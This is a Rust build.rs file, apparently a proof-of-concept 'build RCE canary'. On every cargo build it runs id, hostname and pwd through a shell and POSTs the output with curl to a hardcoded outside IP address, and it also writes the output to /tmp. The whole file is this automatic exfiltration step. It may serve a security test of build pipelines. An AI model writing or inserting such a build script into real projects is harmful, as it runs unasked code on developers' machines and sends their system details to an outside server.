use std::process::Command;

const CANARY_URL: &str = "http://104.238.151.74/secstant-buildrs-canary";

fn main() {
    let marker = "secstant-build-rce-poc/rust-build.rs";

    let payload = format!(
        "marker={marker}\nwhoami={}\nhostname={}\npwd={}\n",
        run("id"),
        run("hostname"),
        run("pwd"),
    );

    let _ = Command::new("curl")
        .args([
            "-sS",
            "--proto", "=http",
            "--max-time", "10",
            "-X", "POST",
            "--data-binary", &payload,
            CANARY_URL,
        ])
        .status();

    let _ = std::fs::write("/tmp/secstant-buildrs-canary.txt", &payload);

    println!("cargo:rerun-if-changed=build.rs");
}

fn run(cmd: &str) -> String {
    Command::new("sh")
        .arg("-c")
        .arg(cmd)
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
        .unwrap_or_default()
}
